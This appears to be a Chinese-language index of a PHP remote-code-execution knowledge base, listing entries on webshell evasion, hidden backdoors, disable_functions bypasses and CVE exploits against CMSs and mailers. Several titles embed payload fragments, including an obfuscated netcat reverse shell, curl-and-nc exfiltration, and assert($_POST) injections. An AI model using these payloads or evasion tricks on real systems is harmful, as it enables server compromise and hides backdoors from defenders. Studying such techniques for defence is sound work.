| [PHP 变量函数后门：$authcheck="array_map" 后 $authcheck($_REQUEST['authcode'],base64_decode($_REQUEST['auth']))，回调名与 base64 代码全请求可控一步 RCE](web-php-rce-variable-function-array-map-request-callback-base64-backdoor.md) | verified | medium | 2026-12-15 |
| [PHP 变量变量读取超全局 $GLOBALS：eval('var_dump($$args);') 只对参数做字母数字下划线白名单时，提交 args=GLOBALS 让 $$args 解析为 $GLOBALS，var_dump 打印全部全局变量（含 flag）](web-php-rce-eval-var-dump-varvar-globals.md) | verified | medium | 2026-12-20 |
| [PHP 可变类与函数调用：echo new $v1($v2()) 模式执行任意函数](web-php-rce-variable-class-function-call-reflection.md) | verified | medium | 2026-11-05 |
| [PHP 可变类名+可变方法直调 new $a($b)->$c()：实例化 SplFileObject 配 php://filter 任意文件读取](web-php-rce-variable-class-method-splfileobject-php-filter-read.md) | verified | high | 2026-12-13 |
| [PHP 后台 eval(file_get_contents($_POST['include']))：白名单只挡 index.php，POST 传远程 URL/本地文件/data 包装器即执行内容 RCE](web-php-rce-eval-file-get-contents-include-param.md) | verified | high | 2026-11-12 |
| [PHP 后门隐藏：assert 藏进核心类文件的普通方法（apply_filters），执行代码放另一文件经 extract($_REQUEST) 后实例调用](web-php-rce-class-method-assert-extract-cross-file-backdoor-hiding.md) | verified | low | 2026-12-22 |
| [PHP 命令注入分隔符黑名单补全绕过：删掉 ; 与 && 后 &/|/|| 仍可拼接，只替换「竖线+空格」时裸 | 直通](web-php-rce-command-separator-blacklist-partial-replace.md) | verified | high | 2026-11-14 |
| [PHP 命令注入绕过黑名单与强制双引号：preg_match 中 \\| 转义错误放行反引号，通配符 ? 绕命令名，换行 +](web-php-rce-command-regex-escape-backtick-glob-newline-bypass.md) | verified | high | 2026-12-14 |
| [PHP 命令白名单 ^[./*t ]+$ 绕过：`. /t*/*` glob 展开执行 /tmp 上传临时文件并落地 webshell](web-php-rce-regex-whitelist-glob-tmp-upload-exec.md) | verified | medium | 2026-11-07 |
| [PHP 命名空间同名函数遮蔽内置 sha1 + 反射调用私有 getHash：在 interesting 命名空间定义 sha1() 接管 SDK 校验，让 sha1($key) === $this->getHash() 恒真绕过 key 验证](web-php-rce-namespace-sha1-shadow-reflection-private-gethash-bypass.md) | verified | high | 2026-12-16 |
| [PHP 回调型 WebShell：array_walk($arr, $e) 以 preg_replace 为回调，数组 [$_POST[pass] => |.*|e] 让“键”当 replacement、值当带 /e 修正符的 pattern 执行代码](web-php-rce-webshell-array-walk-preg-replace-e.md) | verified | high | 2026-12-20 |
| [PHP 回调型 WebShell：uasort($arr, base64_decode($_REQUEST[e])) 把请求参数解码成排序比较器回调，排序过程自动调用 assert 执行请求里的 PHP 代码](web-php-rce-webshell-uasort-comparator-callback.md) | verified | medium | 2026-12-20 |
| [PHP 回调型后门 sink 挖掘：按 callable / mixed $options / handler / callback / invoke 五关键词翻 PHP 手册，用冷门回调函数绕过传统 Webshell 查杀](web-php-rce-webshell-callback-sink-mining-manual-keywords.md) | verified | medium | 2026-12-21 |
| [PHP 回调型后门 WebShell：array_filter 单元素数组 + base64_decode 请求参数分别提供命令与回调函数名（name=命令/pass=system）](web-php-rce-webshell-array-filter-base64-callback-params.md) | verified | high | 2026-12-16 |
| [PHP 回调注册型 WebShell：register_shutdown_function($e, $_REQUEST[...]) 在脚本结束、register_tick_function + declare(ticks=1) 在每个 tick 把请求参数 $e 当回调执行 assert](web-php-rce-webshell-register-shutdown-tick-function-callback.md) | verified | high | 2026-12-20 |
| [PHP 大马免杀：拆分拼接/$$ 变量变量/字符串函数（strrev、str_replace、ltrim/trim、implode、strtok、strtr、str_ireplace）运行时拼出 base64_decode 再 eval，绕过 D盾/河马/深信服/安全狗](web-php-rce-webshell-string-func-dynamic-function-name-eval-bypass.md) | verified | medium | 2026-12-17 |
| [PHP 大马远程读取瘦身：eval(file_get_contents("http://.../x.txt")) 本体缩到几百字节，附 hex URL + PACK("H*") + $$ 与 str_ireplace 拼 file_get_contents 的变体](web-php-rce-webshell-remote-load-file-get-contents-eval-shrink.md) | verified | medium | 2026-12-17 |
| [PHP 审计日志追加写入自身源码：用户名里 ?> 在 // 注释内结束 PHP 模式，再用 <?php 重开标签执行代码](web-php-rce-log-append-comment-tag-escape.md) | verified | high | 2026-12-13 |
| [PHP 应用全量 putenv(HTTP_* 请求头) + system(bash -c) 触发 Shellshock：命令白名单对启动期注入无效，黑名单用非 :; 函数体绕过](web-php-rce-putenv-http-headers-shellshock-bash-c-whitelist-bypass.md) | verified | high | 2026-12-21 |
| [PHP 数组传参绕过内容白名单正则写 webshell：拼接时数组弱类型转成 'Array' 命中 [ _a-zA-Z0-9]+，file_put_contents 第二参数收数组再把元素连接写入](web-php-rce-file-put-contents-array-param-weak-type-regex-bypass-webshell.md) | verified | high | 2026-12-22 |
| [PHP 文档预览 LibreOffice 转换接口命令注入：file 参数直拼 shell_exec 写 WebShell](web-php-rce-document-preview-libreoffice-shell-exec-injection.md) | verified | high | 2026-11-07 |
| [PHP 无参 RCE：localeconv+scandir+next+chdir 逐级上跳并用 show_source 读文件](web-php-rce-no-param-localeconv-scandir-chdir.md) | verified | high | 2026-11-05 |
| [PHP 无参嵌套函数限制下的目录上跳读文件：localtime 秒值 46 取点号与 if(chdir()) 单表达式续读](web-php-rce-no-param-nested-localtime-dot-readfile.md) | verified | high | 2026-12-14 |
| [PHP 无字母数字 payload 长度压缩：NAN/INF 取字母、++ 复用赋值、不可见变量名与 gettext 提取 N](web-php-rce-no-alnum-nan-inf-length-compression.md) | verified | high | 2026-11-15 |
| [PHP 无字母数字 webshell：允许按位或时用等长字符串按位或构造函数名与参数](web-php-rce-no-alnum-bitwise-or-string-construction.md) | verified | medium | 2026-11-16 |
| [PHP 无字母数字自增构造变量函数 RCE：黑名单下用 ++ 拼出函数名执行 cat /f*](web-php-rce-no-alnum-self-increment-variable-function.md) | verified | medium | 2026-11-06 |
| [PHP 构造器 $this->$field 动态属性覆盖含 private 的 id + 析构 file_put_contents：id=../ 穿越出 /tmp 写 webroot，var_export 文本无 <?php 头、值内嵌 <?php ... ?> 访问即执行 getshell](web-php-rce-property-overwrite-destruct-var-export-traversal-php-tag-getshell.md) | verified | high | 2026-12-20 |
| [PHP 模板引擎 {if:} 标签 eval 注入：过滤在前、占位符替换在后，多参数拆词绕过关键词黑名单与 20 字符限制](web-php-rce-template-parseif-eval-placeholder-reassembly.md) | verified | high | 2026-12-14 |
| [PHP 模板生成文件写入：跨字段注释吞掉 ?> 让 HTML 段落入 PHP 执行，无字母数字 XOR 构造 assert($_POST)](web-php-rce-template-write-cross-field-comment-xor-assert.md) | verified | medium | 2026-12-13 |
| [PHP 正则黑名单双重转义：在关键字中插入反斜杠（ca\t /fl\ag）绕过 cat/flag 过滤](web-php-rce-regex-backslash-escape-command-injection.md) | verified | medium | 2026-11-07 |
| [PHP 注入点过滤引号/强制小写/限长时的字符串构造：base64_decode 裸常量 + strtoupper/strtolower 分片拼接写一句话](web-php-rce-base64decode-bareword-case-concat-filter-bypass.md) | verified | low | 2026-12-09 |
| [PHP 混淆后门常见写法：base64/十六进制/自增造串 + 变量函数 + create_function/extract/$_SERVER 通道 隐藏 system 调用](web-php-rce-obfuscated-backdoor-variable-function-tricks.md) | verified | medium | 2026-12-17 |
| [PHP 源码把可控路径拼进 putenv(LD_PRELOAD) + system 触发：上传 .so 改 jpg 后缀，劫持 strcpy 反弹 Shell](web-php-rce-source-putenv-ldpreload-upload-jpg-so.md) | verified | high | 2026-12-13 |
| [PHP 版本差异语法免杀：heredoc 行内闭合、前导反斜杠语句与十六进制数字字符串在不同 PHP 版本的解析差异绕过静态检测](web-php-rce-version-differential-syntax-webshell-evasion.md) | verified | medium | 2026-11-16 |
| [PHP 直接调用 iconv() 触发 CVE-2024-2961：N+32 输出缓冲单请求堆塑形泄露 zend_string，篡改 $_SESSION 数组经 Roundcube preferences 反序列化 RCE](web-php-rce-glibc-iconv-direct-call-roundcube-session-overwrite-cve-2024-2961.md) | verified | medium | 2026-11-08 |
| [PHP 计算器 eval 拼接表达式被右括号闭合导致任意代码执行](web-php-rce-eval-expression-closing-paren-injection.md) | verified | high | 2026-11-05 |
| [PHP 请求头触发式隐蔽后门：base64 解码 header 名/值校验 + base64 命令头 + chr 拼接 system 交给 call_user_func](web-php-rce-header-gated-backdoor-call-user-func.md) | verified | medium | 2026-11-06 |
| [PHP 迭代器 WebShell 免杀：拆分函数名与命令并在运行时重组](web-php-rce-iterator-webshell-split-reassemble.md) | verified | high | 2026-11-05 |
| [PHP 配置写入双重转义：var_export 生成 \' 后 stripslashes 还原单引号，伪静态配置被注入代码](web-php-rce-var-export-stripslashes-config-injection.md) | verified | high | 2026-11-16 |
| [PHP 错误触发型无交互后门：set_error_handler('evil') 注册回调，PHP 报错时才用字符数组拼出的 exec 判断 root 后反弹 shell 并 rm -rf __FILE__ 自删](web-php-rce-error-handler-triggered-one-shot-backdoor.md) | verified | medium | 2026-12-22 |
| [PHP-FPM FastCGI 注入 PHP_ADMIN_VALUE extension：加载恶意 .so 构造函数绕过 disable_functions](web-php-rce-fastcgi-php-admin-value-extension-so.md) | verified | high | 2026-11-17 |
| [PHP-FPM 监听 0.0.0.0:9000 未授权访问：直连伪造 FastCGI 请求，PHP_VALUE auto_prepend_file=php://input 执行任意代码](web-php-rce-php-fpm-exposed-tcp-unauth-fastcgi-auto-prepend.md) | verified | high | 2026-11-17 |
| [PHP7 GC UAF 单文件 exploit（php7-gc-bypass）按 FPM unix socket 配置上传后直接访问，绕过 disable_functions 执行 cmd](web-php-rce-php7-gc-bypass-fpm-unix-socket-cmd.md) | verified | medium | 2026-11-20 |
| [PHP7 OPcache 文件缓存 webshell 绕过 validate_timestamps=1：利用框架发布包 zip/tar 保留的旧文件时间戳（自 2012 未改的 WordPress 文件），把 .bin 头部 timestamp 字段改成该值](web-php-rce-opcache-file-cache-timestamp-validation-bypass-preserved-mtime.md) | verified | medium | 2026-12-22 |
| [PHP7 OPcache 文件缓存 webshell 绕过内存缓存（file_cache_only=0）：等服务器重启让文件缓存回填内存，或用框架中从未加载的过时文件（如 WordPress registration-functions.php）的 .bin 覆盖后请求](web-php-rce-opcache-file-cache-memory-cache-bypass-obsolete-file.md) | verified | medium | 2026-12-22 |
| [PHP7 OPcache 文件缓存二进制 Webshell：本地同版本生成 index.php.bin 并改 system_id/timestamp，经上传路径穿越写入 /tmp/cache/<system_id>/ 让 include 执行恶意字节码](web-php-rce-opcache-file-cache-bin-webshell-systemid-timestamp.md) | verified | high | 2026-12-21 |
| [PHPCMS 2008 /type.php 前台 template 代码注入（CVE-2018-19127）：tag_ 前缀把模板名拼进生成函数体，//../rss 路径折叠把 assert($_POST[1]) 写进 cache_template/rss.tpl.php](web-php-rce-phpcms2008-type-template-tag-code-injection.md) | verified | high | 2026-12-19 |
| [PHPCMS v9 后台 block 模块 type=2 模板内容写入缓存文件并立即 include：可控 template 直接变 PHP 执行](web-php-rce-phpcms-block-template-cache-write-include.md) | verified | medium | 2026-12-13 |
| [PHPCMS v9.5.8 后台低权限 getshell：content.php 的 public_categorys / public_sub_categorys 把 $_GET['menuid'] 传入 tree::get_treeview，eval 双引号字符串内代码注入执行任意 PHP](web-php-rce-phpcms-content-public-categorys-tree-get-treeview-eval-menuid.md) | verified | medium | 2026-12-22 |
| [PHPCMS v9.6.3 后台栏目 setting[page_template] 路径穿越：把可控 HTML 当模板编译并 include 实现 Getshell](web-php-rce-phpcms-category-page-template-traversal-compile-include.md) | verified | medium | 2026-12-17 |
| [PHPEMS 后台标签"模板模式"内容 getshell：blockcontent 序列化存入 x2_block，渲染时 stripSlashes+html_entity_decode 后拼进 eval](web-php-rce-phpems-block-tag-template-eval.md) | verified | high | 2026-11-12 |
| [PHPMailer 5.2.18–5.2.19 CVE-2016-10045：5.2.18 对 Sender 加 escapeshellarg 的修复被 mail() 底层 escapeshellcmd 二次转义打乱，地址多带一个单引号 a'( -OQueueDirectory=/tmp -X/var/www/html/x.php )@a.com 即注入 sendmail 选项写日志 getshell](web-php-rce-phpmailer-cve-2016-10045-single-quote-escapeshellarg-escapeshellcmd-sendmail-x-log.md) | verified | medium | 2026-12-21 |
| [PHPMailer < 5.2.18 CVE-2016-10033：联系表单 email 字段当发件人拼入 mail() 第五参数，quoted-string 本地部分过校验后注入 -OQueueDirectory/-X，让 sendmail 把含 PHP 代码的 From 名日志写入 web 目录 getshell](web-php-rce-phpmailer-cve-2016-10033-sender-email-sendmail-queuedirectory-x-log-webshell.md) | verified | high | 2026-12-19 |
| [PHPMailer ≤6.4.1 validateAddress 任意函数调用：patternselect 可控或全局 php 函数导致代码执行（CVE-2021-3603）](web-php-rce-phpmailer-cve-2021-3603-validateaddress-callable.md) | verified | high | 2026-11-17 |
| [PHPMailer 参数注入打 exim4 MTA：-be 批处理模式 + ${run}/${readsocket} 字符串扩展实现 RCE](web-php-rce-phpmailer-exim-be-expansion-command-exec.md) | verified | high | 2026-11-08 |
| [phpMoAdmin 1.0.9 未授权 RCE：POST object=1;system(...)// 与 listRows 的 find=array();passthru(...);exit; 两条公开 payload 把参数拼进 PHP 代码求值](web-php-rce-phpmoadmin-1-0-9-object-find-param-code-eval-rce.md) | verified | medium | 2026-12-18 |
| [phpMyAdmin 后台“查找并替换”CVE-2016-5734：find 参数拼进 preg_replace 模式并用 %00 截断出 /e，求值 replaceWith 执行 PHP](web-php-rce-phpmyadmin-cve-2016-5734-find-replace-preg-replace-e.md) | verified | high | 2026-11-22 |
| [phpMyWind 5.5 String2Array eval 二阶代码执行：后台 goods_save 把未过滤的 attrid[]/attrvalue[] 拼成 array 字符串存入 attrstr，goodsshow.php / goods_update.php 调 String2Array eval，attrid[] 填 1|{${phpinfo()}} 触发](web-php-rce-phpmywind-string2array-attrstr-eval-attrid.md) | verified | high | 2026-12-18 |
| [phpMyWind 5.5 后台 ajax_do.php action=updataauth 任意文件写入：jsonStr 原样经 Writef 写入 data/cache/auth/auth_<cfg_auth_key>.php，网站标识码即 cfg_auth_key，访问即 webshell](web-php-rce-phpmywind-ajax-updataauth-writef-auth-cache-webshell.md) | verified | high | 2026-12-18 |
| [phpMyWind 5.5 后台「网站信息配置 → 增加新变量」：vartype=number 的 varvalue 未校验直接裸拼进 config.cache.php（单引号被 str_replace 去掉但数字分支不包引号），提交 1;phpinfo(); 生成 $cfg_shell = 1;phpinfo(); 触发代码执行](web-php-rce-phpmywind-webconfig-number-varvalue-config-cache-injection.md) | verified | high | 2026-12-18 |
| [phpStudy Windows 版 php_xmlrpc.dll 后门：Accept-Charset 传 Base64 PHP 代码即执行](web-php-rce-phpstudy-xmlrpc-accept-charset-backdoor.md) | verified | high | 2026-11-09 |
| [PHPUnit CVE-2017-9841：vendor 目录暴露 eval-stdin.php 直接 eval 请求体实现未授权 RCE](web-php-rce-phpunit-cve-2017-9841-eval-stdin.md) | verified | high | 2026-11-18 |
| [phpwind 9.0.2 后台模板管理添加模块：自定义 html 写入数据库（含 PHP 标签），在“调用代码”被引用时执行](web-php-rce-phpwind902-template-module-custom-html-eval.md) | verified | medium | 2026-12-18 |
| [PHPYUN 后台配置任意键值 + 首页生成路径可控：fwrite 写 PHP Webshell（绕过括号替换过滤）](web-php-rce-phpyun-backend-config-index-fwrite-webshell.md) | verified | high | 2026-11-11 |
| [Pi-hole ≤4.3.2 认证 RCE（CVE-2020-8816）：MAC 校验正则未锚定 + exec 拼接，strtoupper 强制大写时用 $PATH 参数扩展重建小写 php -r](web-php-rce-pihole-cve-2020-8816-mac-uppercase-shell-param-expansion.md) | verified | high | 2026-12-14 |
| [Pi-hole ≤4.4 认证 RCE（CVE-2020-11108）：拦截列表 URL 注入 gravity.sh 的 curl 参数，以 root 把 HTTP 响应写进 Web 目录 PHP 文件](web-php-rce-pihole-cve-2020-11108-blocklist-curl-arg-injection-php-write.md) | verified | high | 2026-12-09 |
| [ping 参数校验只锚定开头 + 12 字符长度上限：用换行符在 IP 后另起一条命令，5 个字符内完成注入](web-php-rce-ping-ip-regex-no-end-anchor-newline-short-command.md) | verified | medium | 2026-11-08 |
| [ping 黑名单漏换行的命令注入：%0a 起新命令 + curl 落地 sh 脚本 + nc 外带 flag](web-php-rce-ping-blacklist-newline-curl-staged-script-nc-exfil.md) | verified | high | 2026-11-14 |
| [Piwik 超级管理员上传恶意插件 ZIP 激活即 RCE：插件管理器回调插件类的 install()/activate() 生命周期钩子执行任意 PHP；plugins 目录不解析 PHP，改由钩子往站点根目录写 webshell](web-php-rce-piwik-superuser-plugin-upload-install-hook-webshell.md) | verified | high | 2026-12-22 |
| [Pluck CMS blog_save_post 分类字段未过滤：单引号逃逸写入文章 PHP 文件导致后台代码执行](web-php-rce-pluck-blog-save-post-category-quote-escape.md) | verified | low | 2026-12-14 |
| [Pluck CMS 页面编辑 save_page 拼接写 PHP：hidden 参数未过滤单引号闭合 $data 写 shell，4.7.1 另可用反斜杠+单引号绕过 sanitize](web-php-rce-pluck-save-page-hidden-quote-escape.md) | verified | high | 2026-12-14 |
| [PopojiCMS 2.0.1 后台 Meta Social 设置无过滤写入 meta_social.txt，主题 index.php include 固定文件导致 RCE](web-php-rce-popojicms-metasocial-txt-include.md) | verified | high | 2026-11-09 |
| [POSCMS 已知 SYS_KEY 伪造 dr_authcode 的 code 参数放行 html 扩展名：SSRF 拉取攻击者含 PHP 的 html 落盘，Apache AddHandler .html 解析后 GetShell](web-php-rce-poscms-downfile-dr-authcode-forge-html-upload-addhandler-getshell.md) | verified | medium | 2026-12-16 |
| [preg_match 函数黑名单下用 chr() 拼接函数名经 PHP 变量函数调用 readfile 读文件](web-php-rce-chr-concat-variable-function-blacklist-bypass.md) | verified | high | 2026-11-08 |
| [preg_match 白名单失配即执行：`\create_function` 进入 else 分支，arg 闭合匿名函数体注入命令](web-php-rce-preg-match-fail-open-backslash-create-function.md) | verified | high | 2026-12-14 |
| [preg_replace /e 修饰符把替换串当 PHP 执行，配合不区分大小写的自过滤绕过](web-php-rce-preg-replace-e-modifier-case-insensitive-blacklist-bypass.md) | draft | high | 2026-11-08 |
| [preg_replace /e 固定替换串 strtolower("\\1") 的反向引用注入：subject 匹配文本回填进双引号字面量，借 ${phpinfo()} 复杂变量语法执行代码（GET 参数名点号被转下划线，pattern 改用 \S*）](web-php-rce-preg-replace-e-backreference-strtolower-doublequote-complex-syntax.md) | verified | high | 2026-12-20 |
| [PrestaShop 1.7.4.4 后台客服 IMAP URL 配置拼入 imap_open：留言同步触发 -oProxyCommand 命令执行（CVE-2018-19518）](web-php-rce-prestashop-imap-url-config-imap-open-rce.md) | verified | medium | 2026-12-17 |
| [qdPM <9.1（CVE-2020-7246）：普通用户 myAccount/update 的 photo_preview 路径穿越 unlink 删 .htaccess，再借 photo 上传 PHP 到 users 目录 getshell](web-php-rce-qdpm-cve-2020-7246-photo-preview-unlink-htaccess-upload.md) | verified | high | 2026-12-09 |
| [rConfig v3.9.2 未授权命令注入：ajaxServerSettingsChk.php 把 rootUname 拼进 sudo 命令，`;cmd #` 直接 RCE（CVE-2019-16662）](web-php-rce-rconfig-ajaxserversettingschk-rootuname-command-injection.md) | verified | high | 2026-12-14 |
| [rConfig v3.9.2 登录后命令注入：search.crud.php 的 catCommand 拼入 find|xargs 管道，`""&&$(cmd)#` 执行（CVE-2019-16663）](web-php-rce-rconfig-search-crud-catcommand-command-injection.md) | verified | high | 2026-12-14 |
| [runkit_function_add 动态函数体注入：用户可控 rule 被编译为 PHP 函数体执行](web-php-rce-runkit-function-add-rule-body.md) | verified | high | 2026-11-06 |
| [sdcms v1.9 后台模板编辑写文件：check_bad 关键字黑名单用字符串拼接绕过，经模板 include 在站点根生成一句话](web-php-rce-sdcms-theme-edit-checkbad-concat-webshell.md) | verified | high | 2026-12-14 |
| [SeaCMS 12.9 后台 admin_ping.php 设置项未过滤拼接写入 data/admin/ping.php 导致代码执行](web-php-rce-seacms-admin-ping-post-write-php-code.md) | verified | high | 2026-11-08 |
| [SeaCMS 12.9 后台内置 Ebak 备份 mypath 路径穿越 + tablename 注入 config.php getshell（CVE-2024-55461）](web-php-rce-seacms-ebak-backup-mypath-traversal-tablename-config-injection.md) | verified | high | 2026-12-12 |
| [SeaCMS 13.0 admin_files.php 后台文件编辑前缀白名单绕过：写 templets/admin_files.htm 后被 include 执行（CVE-2024-42599）](web-php-rce-seacms-cve-2024-42599-admin-files-template-write-include.md) | verified | high | 2026-12-11 |
| [SeaCMS search.php order 参数模板标签注入：}{end if}{if:1) 闭合/重开标签注入 PHP，system($_POST[cmd]) 任意命令](web-php-rce-seacms-search-order-template-tag-injection-command-exec.md) | verified | high | 2026-12-11 |
| [SeaCMS 前台 comment/api 的 rlist 变量覆盖 SQL 注入：报错写入 data/mysqli_error_trace.php，借过滤器删除 hex 把 *hex/ 拼成 */ 闭合注释执行 PHP](web-php-rce-seacms-comment-rlist-sql-error-trace-comment-breakout.md) | verified | high | 2026-12-14 |
| [SeaCMS 前台 comment/api 负数 page 引发 limit 语法错误：报错日志 mysqli_error_trace.php 的 Page URL 行注入 payload=*/phpinfo();/* 注释闭合 RCE](web-php-rce-seacms-comment-page-negative-limit-error-trace-url-breakout.md) | verified | high | 2026-12-15 |
| [SeaCMS 后台 admin_config.php 保存配置只过滤值不过滤键名：edit___ 前缀 POST 键注入 $configstr 写入 config.cache.inc.php 代码执行](web-php-rce-seacms-admin-config-edit-key-name-config-write.md) | verified | high | 2026-12-15 |
| [SeaCMS 后台图片水印设置写配置：addslashes 后再删单引号造成转义反转，悬挂反斜杠吃掉闭合引号注入 PHP 代码](web-php-rce-seacms-admin-config-mark-quote-escape-inversion-php-write.md) | verified | medium | 2026-11-16 |
| [SeaCMS 计划任务 filename 路径穿越 include：后台写 txt 加 SQL 高级助手改 sea_crons 组合 getshell](web-php-rce-seacms-admin-cron-filename-txt-include.md) | verified | high | 2026-11-17 |
| [Smarty {php} 标签模板代码执行：后台模板编辑写入 {php}system(...){/php}，被 Smarty_Compiler 编译为原生 <?php ?> 在前台渲染执行](web-php-rce-smarty-php-tag-template-edit-rce.md) | verified | high | 2026-12-13 |
| [spl_autoload 直接调用即 include：类名映射同名 .inc/.php 文件，payload 藏在非 .php 扩展里做免杀加载](web-php-rce-spl-autoload-direct-include-inc-webshell.md) | verified | high | 2026-12-10 |
| [SQLite 数据库当函数名载体：先 file_put_contents 落地 .db，再用 PDO queryString 切片取出 system](web-php-rce-webshell-sqlite-query-string-function-name.md) | verified | medium | 2026-11-08 |
| [SSI 注入：用户输入落入 mod_include 解析页面，用 <!--#EXEC cmd--> 执行命令并以大小写绕过小写过滤](web-php-rce-ssi-injection-user-input-exec.md) | verified | high | 2026-11-12 |
| [taocms 栏目缓存 getshell：栏目别名入库后原样拼进 cat_array.inc，wap 页面 include 触发代码执行](web-php-taocms-category-cache-array-include-getshell.md) | verified | high | 2026-11-14 |
| [taocms 网站设置写 config.php：Sqlite 分支把单引号替换为两个单引号，\\' 逃逸字符串注入 eval 致 RCE](web-php-taocms-config-write-safeword-quote-escape-getshell.md) | verified | high | 2026-11-14 |
| [Textpattern 后台 Files 功能不校验扩展名：admin 会话上传 PHP 落 files/ 目录直接执行 getshell](web-php-rce-textpattern-files-unrestricted-php-upload-webshell.md) | verified | high | 2026-11-13 |
| [ThinkCMF 1.6.0 / ThinkPHP 3 Auth 权限规则 condition 字段 eval 代码执行：SQL 注入写 sp_auth_rule.condition 为 1);phpinfo();die();//，低权限用户（uid≠1）访问对应 URL 触发](web-php-rce-thinkcmf-iauth-condition-eval-auth-rule-sqli-write.md) | verified | high | 2026-12-19 |
| [ThinkerCMS 1.4 后台 cropzoomUpload 图片裁剪任意代码执行：imageSource 的 URL path 经 pathinfo 拼出 _crop.php 落盘路径，?1.jpg 骗过 GD 加载函数后缀判断，jpg_payload 生成的图片马扛过 GD 重编码 getshell](web-php-rce-thinkercms-cropzoomupload-imagesource-pathinfo-gd-webshell.md) | verified | high | 2026-12-22 |
| [ThinkPHP 自定义后台 GlobalAction dEdit：data[100] 拼入 Action 函数名的代码注入 getshell](web-php-rce-thinkphp-custom-backend-globalaction-dedit-file-write-code-injection.md) | verified | medium | 2026-11-18 |
| [Token 协商 + X-CSRF-TOKEN 异或的自定义会话型 PHP WebShell](web-php-rce-webshell-session-token-xor-csrf-header.md) | verified | high | 2026-11-12 |
| [TP5 CMS 后台 debug 配置写入的 <>? 过滤绕过：闭合 return 数组后在 return 表达式里用 &&eval 或反引号执行](web-php-rce-tp5-cms-debug-config-write-return-expression-append-bypass.md) | verified | high | 2026-11-17 |
| [TuziCMS do_fenye 分页配置写入代码注入：I() 默认过滤不转义单引号，值闭合数组元素写入 config_fenye.php 执行（CNVD-2020-45406）](web-php-rce-tuzicms-do-fenye-config-write-rce.md) | verified | high | 2026-11-16 |
| [TWCMS 后台伪静态设置把 webdir 原样拼进生成的 .htaccess：注入 </IfModule> 与 SetHandler 后上传 jpg 缩略图按 PHP 解析 getshell](web-php-rce-twcms-webdir-htaccess-sethandler-jpg-webshell.md) | verified | high | 2026-11-16 |
| [vBulletin 5.x 前台 RCE（CVE-2019-16759）：routestring=ajax/render/widget_php 变量覆盖 widgetConfig[code] 进入模板 eval](web-php-rce-vbulletin-cve-2019-16759-widget-php-routestring-eval.md) | verified | high | 2026-12-14 |
| [WAF 下命令注入用 bash 通配符 ? 打散命令与路径：/???/??t /???/??ss?? 读 passwd、/???/?c.??????????? -e /???/b??h 2130706433 1337 反弹 shell（长整型 IP 去掉点）、echo /*/*ss* 枚举；用 ? 不用 *](web-php-rce-bash-wildcard-glob-command-path-waf-bypass-long-ip-reverse-shell.md) | verified | high | 2026-12-20 |
| [watchbird 后台 change() 任意键值写入：config_path 经 $$key 覆盖后任意文件写入 Web 根 RCE](web-php-rce-watchbird-config-change-config-path-overwrite-webshell.md) | verified | high | 2026-11-08 |
| [WBCE CMS 后台语言包安装把上传文件直接 require：file_get_contents 校验不严导致任意 PHP 解析执行（CVE-2022-25099）](web-php-rce-wbce-install-language-file-getcontents-rce.md) | verified | high | 2026-11-08 |
| [WCMS 文章编辑器图片上传任意文件上传 RCE：后缀取文件名首个点后内容 + 恒定日期随机名，PHP 载荷落 static/attached 直接解析](web-php-rce-wcms-article-upload-extension-control-rce.md) | verified | medium | 2026-12-10 |
| [WebShell 免杀组合：EXTR_IF_EXISTS 只覆盖已声明的局部变量，请求参数经函数返回值与嵌套数组两级下标洗进 eval](web-php-rce-webshell-extract-if-exists-predeclared-var-eval.md) | verified | high | 2026-12-14 |
| [WebShell 命令执行失败（disable_functions）：phpinfo 查禁用列表，改用漏网的 proc_open + 管道描述符脚本执行命令](web-php-rce-disable-functions-phpinfo-unblocked-proc-open-pipe.md) | verified | high | 2026-12-16 |
| [WeGIA 备份恢复文件名未转义拼接 shell_exec 导致命令注入（CVE-2026-28409）](web-php-rce-wegia-backup-filename-command-injection.md) | verified | medium | 2026-11-05 |
| [WeLive5 客服系统后台语言文件编辑器写 PHP 代码 getshell](web-php-rce-welive-language-file-editor-webshell.md) | verified | high | 2026-11-18 |
| [Windows IIS 同站点启用 ASP.NET：写入 .aspx webshell 绕过 PHP disable_functions](web-php-rce-iis-aspx-webshell-disable-functions-bypass.md) | verified | high | 2026-11-18 |
| [Windows PHP 用 COM 组件绕过 disable_functions：WScript.shell/Shell.Application 执行 cmd](web-php-rce-disable-functions-windows-com-wscript-shell.md) | verified | high | 2026-11-17 |
| [WonderCMS installModule 主题 zip 远程安装：登录页 XSS 借管理员会话拉取恶意主题落 WebShell](web-php-rce-wondercms-installmodule-theme-zip-csrf-xss.md) | verified | high | 2026-11-08 |
| [WordPress <= 4.7.1 找回密码页 Host 头注入 PHPMailer（CVE-2016-10033）：SERVER_NAME 拼进 sendmail -f，借 exim4 -be + ${substr} 现造空格与斜杠执行命令](web-php-rce-wordpress-cve-2016-10033-host-header-exim-substr-rce.md) | verified | high | 2026-12-21 |
| [WordPress Bricks Builder 未授权 RCE（CVE-2024-25600）：REST render_element 只校验前端可见 nonce，queryEditor 直达 eval](web-php-rce-bricks-builder-cve-2024-25600-rest-nonce-eval.md) | verified | high | 2026-11-11 |
| [WordPress CM Download Manager <= 2.0.0 插件 CMDsearch 代码注入（CVE-2014-8877）：/cmdownloads/?CMDsearch=".phpinfo()." 闭合拼接执行任意 PHP，依次 phpinfo 看 disable_functions、scandir 列目录、file_get_contents 读 wp-config.php 拿数据库口令](web-php-rce-wordpress-cm-download-manager-cve-2014-8877-cmdsearch-code-injection.md) | verified | medium | 2026-12-21 |
| [WordPress GutenKit 插件 REST 安装端点缺 permission_callback：未授权 download_url 拉取远程 zip 解压到 wp-content/plugins 落地 WebShell（CVE-2024-9234）](web-php-rce-wordpress-gutenkit-cve-2024-9234-plugin-install-upload-rce.md) | verified | high | 2026-11-08 |
| [WordPress 后台弱口令 + 主题文件编辑器写入 PHP：管理员会话直接改 comments.php getshell](web-php-wordpress-admin-weak-password-theme-editor-rce.md) | verified | high | 2026-11-07 |
| [WP Super Cache 后台缓存路径未转义写入 wp-cache-config.php 导致 RCE（2021 年 1.7.1 认证漏洞）](web-php-rce-wp-super-cache-cache-path-config-injection.md) | verified | high | 2026-11-17 |
| [wuzhicms 附件管理 ueditor 把可控 setting 经 set_cache 写入 .php 缓存文件，同一路由 get_cache include 触发 RCE](web-php-rce-wuzhicms-ueditor-cache-write-include.md) | verified | high | 2026-11-14 |
| [Xceedium Xsuite（CA PAM）未认证 RCE 链（CVE-2018-9022）：32 空白/NUL shared_key 绕过 checkSharedKey → PUTCONFS 的 base64+unserialize post 写 failover.cfg → linkDB eval 拼接 $param_ 变量执行 shell_exec](web-php-rce-xceedium-xsuite-cve-2018-9022-failover-cfg-eval.md) | verified | medium | 2026-12-17 |
